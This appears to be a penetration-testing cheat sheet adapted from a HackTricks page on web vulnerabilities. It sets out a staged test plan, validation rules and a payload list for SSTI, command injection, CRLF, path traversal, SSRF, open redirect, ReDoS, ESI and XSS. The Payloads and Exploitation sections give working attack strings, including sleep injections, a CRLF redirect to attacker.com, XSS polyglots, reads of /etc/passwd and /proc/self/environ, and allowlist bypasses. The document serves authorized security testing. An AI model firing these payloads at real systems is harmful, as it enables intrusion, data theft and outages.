# Web Vulns Shotgun Payloads & Differential Probes

`pentesting-web/pocs-and-polygloths-cheatsheet/web-vulns-list.md` · **vuln** · [raw HackTricks page](../../../knowledge/raw/pentesting-web/pocs-and-polygloths-cheatsheet/web-vulns-list.md)

> A cheat sheet of shotgun payloads and differential/parser-discrepancy probes to fire at reflected input to quickly reveal SSTI, command injection, CRLF/header injection, path traversal, SSRF/open-redirect, ReDoS, ESI/XSLT, XSS, and parser-mismatch bugs before pivoting to the dedicated technique.

## Fire when you see (fingerprints)
- Any endpoint that reflects user input into response body, headers, redirects, or downstream API paths
- Reflections where arithmetic/template delimiters, CRLF, or path segments might be interpreted
- Multi-component stacks (WAF + gateway + framework) that may parse bodies/headers/URLs differently
- Frontends that concatenate user-controlled route params/JSON into fetch()/XHR paths (CSPT/OSRF)
- Apps that strip ASCII then normalize (Unicode normalization surface)


## Test Plan
> Senior-tester execution order for this class. Each case — *trigger* (precondition/observable to confirm first) · *do* (exact action/payload) · *expect* (the signal that means susceptible) · *→* pass/fail routing · floor note where a rung is dangerous. This plan is the executable overlay; the Detection/Exploitation/Payloads sections below are its reference. The card feeds hypotheses — prove on-target and pass the 8-gate before it is a finding.

**P0 · Precondition & trigger-confirm**
- [P0.1] *do:* pick an endpoint and confirm user input lands in the response body/header/redirect Location/downstream API path · *expect:* the exact submitted token echoes back somewhere observable · *→* pass: P1 · fail: no reflection, stop (this is a reflected-input cheatsheet).
- [P0.2] controlled accounts; proxy on with a raw-byte request editor; Collaborator/OOB host ready; capture clean baseline (status/length/headers/timing) per sink.

**P1 · Surface mapping**
- [P1.1] Body reflections — value echoed into HTML/JSON/text where template/arithmetic/markup delimiters might evaluate.
- [P1.2] Header/redirect reflections — value echoed into Location/Content-Type/Set-Cookie (CRLF surface) and into 30x redirects (open-redirect/SSRF surface).
- [P1.3] Downstream-path concatenation — route params/JSON spliced into fetch()/XHR paths or server-side URLs (CSPT/OSRF/SSRF).
- [P1.4] Multi-parser seams — WAF+gateway+framework that may parse body/headers/URL differently (desync + body-parser differential); strip-then-NFKC normalization surface.

**P2 · Detection probes**
- [P2.1] *do:* fire the shotgun polyglot block (use the polyglot block in Payloads) at each sink, diff vs baseline · *expect:* a delta — `49`/`[7*7]` reflection, injected Location, SSI/ESI render, traversal content, redirect to attacker, XSS fire · *→* pass: P3 for that class; fail: next probe.
- [P2.2] *do:* blind code/template oracle — numeric baseline `1337` vs error-raiser `(1/0).zxy.zxy`; Jinja `{{1/(1==1)}}` vs `{{1/(1==2)}}` alternating + a second independent pair + cache-buster · *expect:* status/length/time flips with the true/false pair, not a lone syntax error · *→* pass: P3; fail: not SSTI here.
- [P2.3] *do:* Unicode normalization canaries `%e2%84%aa` / `%ef%bc%87` / `%ef%bc%82` · *expect:* they mutate server-side to `K` / `'` / `"` (dangerous char appears only post-NFKC) · *→* pass: P4.1 bypass; fail: next probe.
- [P2.4] *do:* URL-parser discrepancy + cookie-prefix confusion probes (userinfo `@`, `%09`/`%0d%0a`/`%E2%80%A8` separators; leading U+2000 before `__Host-`) · *expect:* allowlist parser and fetch parser disagree, or a prefixed cookie is accepted · *→* pass: P5; fail: next probe.
- [P2.5] *do:* body-parser/content-type differential — replay one field as form-urlencoded, JSON, multipart; NUL-adjacent JSON member; duplicate multipart boundary; plus desync canaries (spaced `Host :`, multiline CL, TRACE) · *expect:* edge and origin extract different values from the same bytes · *→* pass: P5; fail: stop.

**P3 · Confirmation**
- [P3.1] *do:* deterministic single-variable confirm — send the literal control (`7*7` as text) vs the active payload (`{{7*7}}`); for the Jinja oracle tabulate the alternating true/false responses · *expect:* active renders `49` / oracle diverges while the control does not — unambiguous that the delimiter is interpreted · *→* pass: P4. Treat a 200 OK or a bare syntax error as triage only, never proof.

**P4 · Exploitation ladder**
- [P4.1] *do:* pivot each confirmed canary to its dedicated card at one benign proof — SSTI→engine RCE (ssti), CRLF→response-split a fake header/`<script>`, LFI→`/etc/passwd` or `/proc/self/environ`, SSRF→single Collaborator hit, open-redirect→redirect to attacker, ESI/XSLT→one `cmd`/`system-property` echo · *expect:* the class-specific proof lands · *→* pass: P5 · floor: one-record/one-callback proof then stop.
- [P4.2] *do:* ReDoS — on a controlled target only, send ONE catastrophic-backtracking input (patterns in Payloads) and measure response time vs baseline at LOW volume · *expect:* a clear super-linear timing trend from a single request · *→* pass: report the missing input-length/complexity limit · floor: STOP at the timing trend — never loop or scale it; DoS/ReDoS-at-scale is off-limits, do not degrade availability.

**P5 · Escalation & chaining**
- [P5.1] ride each confirmed primitive to its ceiling and name the chain: SSTI canary → engine RCE (ssti); CSPT → cache deception via `../../../v1/token.css` (cache-deception); body-parser differential → WAF bypass when the edge blocks the marker but the origin still extracts it (proxy-waf-protections-bypass); cookie prefix confusion → `__Host-` override / cookie injection (hacking-with-cookies). Pivot condition = the differential/canary already confirmed in P3.

**P6 · Validation (8-gate) & evidence**
- [P6.1] capture baseline + payload request/response, the one changed byte/param, rendered-vs-literal proof (e.g. `49`), the alternating-oracle table, raw req/resp, screenshot/HAR. Run the 8-gate; severity = the demonstrated class ceiling (SSTI proven to RCE, not "polyglot reflected"). Confirm any SVG/`data:` XSS in an isolated browser profile before claiming exploitable.

**P7 · Write-back**
- record confirmed / refuted / blocked-by-control + evidence ref per sink into this card's `## Live results` and engagement memory; a refuted canary (no normalization, no body-parser gap) is first-class and saves the next pass.


## Validator

> Discovery ≠ validation (`methodology/VALIDATORS.md`). The finder proposes; a clean-context validator observes this oracle on a replay. The finder never sets `confirmed` or severity.

- **Oracle (signal = real):** a confirmed canary here is TRIAGE, never proof — the deterministic signal is the class-specific oracle of the dedicated card each canary pivots into, observed by a clean-context validator on a replay: SSTI → `{{7*7}}`→`49` rendered (vs the literal `7*7` control) then the engine card's benign RCE marker; CRLF → the injected header lands as a REAL header line (not body-reflected); LFI → one benign sentinel file (`/etc/hostname`) returned verbatim; SSRF/open-redirect → a unique-token OOB callback / a `Location` to an external origin; XSS → a benign DOM marker EXECUTES in a headless browser; body-parser/normalization differential → edge and origin extract DIFFERENT values from the same bytes, verified on a state/echo endpoint (not `200`-alone). The one rung this card owns is the blind error oracle: a stable status/length/time flip across alternating TRUE/FALSE pairs (`{{1/(1==1)}}` vs `{{1/(1==2)}}`) + a second independent pair + cache-buster — never a lone syntax error.
- **Success shapes:** `{{7*7}}`/`${7*7}`/`<%= 7*7 %>`/`#{7*7}` → `49`; the Jinja div-by-zero error oracle flips over ≥N alternating reps; a command-injection sleep polyglot timing delta; a Unicode canary mutating server-side post-NFKC (`%e2%84%aa`→`K`, `%ef%bc%87`/`%ef%bc%82`→`'`/`"`); a URL-parser discrepancy (allowlist parser vs fetch parser disagree — userinfo `[@`, `%09`/`%0d%0a`/`%E2%80%A8`/`%E2%80%A9` separators); a cookie-prefix accepted (U+2000 before `__Host-`, `$Version=1` split); a CRLF-injected `Location`/`Set-Cookie` line; traversal content / `/proc/self/environ`; a redirect to `//attacker`; an SVG `<use>`+`data:` XSS when classic `img/onerror` is filtered; a body-parser differential (omit Content-Type, form→multipart, NUL-adjacent JSON member, duplicate boundary, RFC-2231 continuations). A lone `200 OK` or a bare syntax error is NOT a success shape — triage only.
- **Benign proof (floor):** one-record / one-callback / one-DOM-marker per pivoted class, then STOP; confirm any SVG/`data:` XSS in an isolated browser profile; ReDoS = a SINGLE catastrophic-backtracking input measured for the super-linear timing trend then STOP — never loop or scale (scope bans DoS; parser errors can degrade availability — authorized systems only).
- **Severity:** set by the oracle from demonstrated reach via `methodology/SEVERITY-RUBRIC.md` (precondition recorded separately from impact). Anchor: the demonstrated ceiling of the bug the canary pivots INTO (SSTI proven to engine RCE = Critical; CRLF→response-split XSS = Medium/High; LFI/SSRF/open-redirect per their own card), never "polyglot reflected." A canary that only triaged (no class oracle landed) is `unreached`, not a severity.
- **Fallback:** clean deterministic oracle per pivoted class (the blind TRUE/FALSE error oracle is itself deterministic over ≥N reps + a second pair + cache-buster); a canary is triage, the dedicated card's oracle is the proof — no LLM-judge.

**Dedup:** mixed · key = per confirmed sink×class (each param/sink × bug class = its own finding, deduped on the dedicated card = per-input), while a single systemic parser-differential / Unicode-normalization root cause reused across the app collapses-by-root-cause + count (`methodology/FINDING-LIFECYCLE.md §4`)


## Detection
- Fire the shotgun block ({{7*7}}[7*7], sleep polyglots, CRLF Location, SSI/ESI, traversal, open-redirect, XSS polyglots) and diff responses vs baseline
- Blind SSTI/code-injection: compare numeric baseline 1337 vs error-raiser (1/0).zxy.zxy; do not count a syntax error alone as SSTI proof
- Jinja blind error oracle true/false pair: {{ 1 / (1 == 1) }} renders vs {{ 1 / (1 == 2) }} divides by zero; compare status/length/headers/URL/time over alternating requests + second independent pair + cache-buster
- Unicode normalization canaries: %e2%84%aa (Kelvin K), %ef%bc%87 / %ef%bc%82 (fullwidth quotes) - watch if they mutate to K/'/"
- URL parser discrepancy probes for open-redirect/SSRF allowlists
- Cookie prefix-confusion probes (browser vs backend parser)
- Desync canaries (Host : spaced, multiline Content-Length, TRACE)
- CSPT/JSON gadget probes in route params and uploaded JSON
- Content-Type/body-parser differential: replay same field as form-urlencoded, JSON, multipart; NUL-adjacent JSON member canary; duplicate multipart boundary params


## Exploitation
- SSTI/code injection -> pivot to SSTI page once engine identified
- CRLF/header injection -> response splitting (inject Location/Content-Type/full fake HTTP response + <script>)
- LFI/path traversal (/etc/passwd, ../../../../etc/hosts, backslash and Windows variants, /proc/self/environ)
- SSRF/RFI (http://<collaborator>/mal.php, \\<collaborator>\mal.php)
- Open redirect (www.whitelisted.com.evil.com, //google.com, javascript:alert(1))
- ReDoS catastrophic backtracking ((\w*)+$, ([a-zA-Z]+)*$, ((a+)+)+$)
- SSI/ESI/XSLT injection (<!--#exec cmd="ls"-->, <esi:include>, <esi:assign>/<esi:vars> for Chrome XSS-filter bypass, xsl:value-of system-property)
- XSS (polyglot payloads, SVG <use href=data: ...onerror> when img/onerror filtered)
- CSPT -> OSRF / cache-deception chains; JSON/WEBP polyglot gadget when upload does naive magic-byte validation but frontend later JSON.parse()s it
- HTTP desync when front-end/back-end disagree on header parsing


## Escalation
- SSTI canary -> engine-specific RCE (SSTI page)
- CSPT -> cache deception (../../../v1/token.css caches authenticated JSON under static-looking suffix)
- Body-parser differential: if edge blocks baseline marker but forwards malformed version and origin still extracts marker -> WAF bypass
- Cookie prefix confusion -> __Host- cookie override / cookie injection


## Bypasses
- Unicode-after-filter: dangerous char appears only after NFKC/NFKD normalization (Kelvin sign, fullwidth quotes)
- URL allowlist bypass: <allowed>[@<attacker> ('[' in userinfo effective vs Spring validation), <allowed>:443\@<attacker>, [::1]@[::1]@<attacker>, %09/%0d%0a/%E2%80%A8/%E2%80%A9 separators before a second parser
- Cookie prefix check bypass: leading Unicode whitespace (U+2000) before __Host-name normalizes server-side; legacy $Version=1 splits one cookie into multiple logical cookies on some Java stacks
- Body parser differential: omit Content-Type, swap form-urlencoded->multipart, RFC 2231 boundary*0=/boundary*1= continuations, NUL byte adjacent to JSON member name, duplicate/ambiguous multipart boundary params
- XSS filter bypass via SVG <use> + data: URL when classic img/onerror filtered; ESI var-assembly to reconstruct 'script'


## Payloads
```
{{7*7}}[7*7]  and  {{7*7}}${7*7}<%= 7*7 %>${{7*7}}#{7*7}${{<%[%'"}}%\
1;sleep${IFS}9;#  /  /*$(sleep 5)`sleep 5`*/-sleep(5)-'... (command-injection polyglot)
%0d%0aLocation:%20http://attacker.com  (CRLF)
'"><img src=x onerror=alert(1) />  and large XSS polyglot (-->'"/></sCript><deTailS open x=">" ontoggle=(confirm)``>)
../../../../../../etc/hosts , /proc/self/environ , C:/windows/system32/drivers/etc/hosts
(1/0).zxy.zxy  ;  {{ 1 / (1 == 1) }} vs {{ 1 / (1 == 2) }}
%e2%84%aa %ef%bc%87 %ef%bc%82  (Unicode normalization)
<allowed>[@<attacker> ; <attacker>%E2%80%A8<allowed>
{"probe"\x00:"CANARY"} (raw NUL) ; multipart boundary="x",boundary=y
<svg><use href="data:image/svg+xml,<svg id='x'...><image href='1' onerror='alert(1)'/></svg>#x" />
../../admin/users ; ..%2f..%2fadmin/users ; ..;/..;/admin/users ; ../../../v1/token.css ; {"aaa":"WEBP","_id":"../../../../CSPT?"}
```


## Tools
- Burp (raw request editor to preserve exact bytes)
- Collaborator / OOB callback host
- cache-busting (#fragment, ?r=)


## Notes
- Treat canaries as triage, not proof: a syntax error alone is not SSTI; 200 OK alone does not prove a field was extracted - verify server-side state/echo
- Confirm browser support for SVG/data: XSS probe in isolated profile before claiming exploitable
- Parser-differential body fuzzing found real JSON/XML/multipart disagreements across major WAF/framework combos (WAFFLED)
- Test only authorized systems - parser errors can cause availability problems


## Related
- ssti-server-side-template-injection/README.md
- unicode-injection/unicode-normalization.md
- ssrf-server-side-request-forgery/url-format-bypass.md
- hacking-with-cookies/README.md
- http-request-smuggling/README.md
- client-side-path-traversal.md
- cache-deception/README.md
- proxy-waf-protections-bypass.md
- cross-site-scripting cheat sheet
